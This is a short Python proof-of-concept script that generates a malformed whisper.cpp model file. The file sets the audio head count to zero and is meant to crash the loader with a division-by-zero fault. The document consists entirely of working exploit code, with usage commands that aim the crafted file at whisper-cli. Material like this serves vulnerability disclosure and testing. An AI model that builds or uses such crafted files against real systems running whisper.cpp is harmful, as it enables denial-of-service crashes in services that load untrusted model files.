#!/usr/bin/env python3
"""
PoC generator for whisper.cpp (v1.9.6) malicious-model division by zero.

The model loader (src/whisper.cpp, whisper_model_load) reads hparams from the
model file with read_safe() and performs no validation. A crafted model file
with n_audio_head = 0 reaches `n_state / n_head` in
whisper_build_graph_encoder() (src/whisper.cpp:2096), raising SIGFPE.

Usage:
    python3 mk_whisper_fpe.py evil.bin
    ./whisper-cli -m evil.bin -f any.wav       # -> SIGFPE (Floating point exception)
"""
import struct, sys

out = sys.argv[1]

MAGIC = 0x67676d6c  # "ggml"

# whisper_hparams: 11 x int32, with n_audio_head = 0 (field index 3)
#   n_vocab, n_audio_ctx, n_audio_state, n_audio_head,
#   n_audio_layer, n_text_ctx, n_text_state, n_text_head,
#   n_text_layer, n_mels, ftype
hparams = struct.pack(
    "<11i",
    51864,  # n_vocab
    1500,   # n_audio_ctx
    384,    # n_audio_state
    0,      # n_audio_head  <-- malicious: division by zero
    4,      # n_audio_layer
    448,    # n_text_ctx
    384,    # n_text_state  (== n_audio_state, passes the only assert in Debug)
    6,      # n_text_head
    4,      # n_text_layer
    80,     # n_mels
    1,      # ftype = F32
)

data = struct.pack("<I", MAGIC) + hparams

# mel filters section: n_mel, n_fft, then n_mel*n_fft floats
n_mel, n_fft = 80, 4
data += struct.pack("<ii", n_mel, n_fft)
data += struct.pack("<" + "f" * (n_mel * n_fft), *([0.0] * (n_mel * n_fft)))

# vocab section: n_vocab then (len + bytes) per token.
# Keep it minimal; the loader pads missing tokens automatically.
data += struct.pack("<i", 1)
data += struct.pack("<I", 3) + b"abc"

open(out, "wb").write(data)
print("wrote", out, len(data), "bytes")
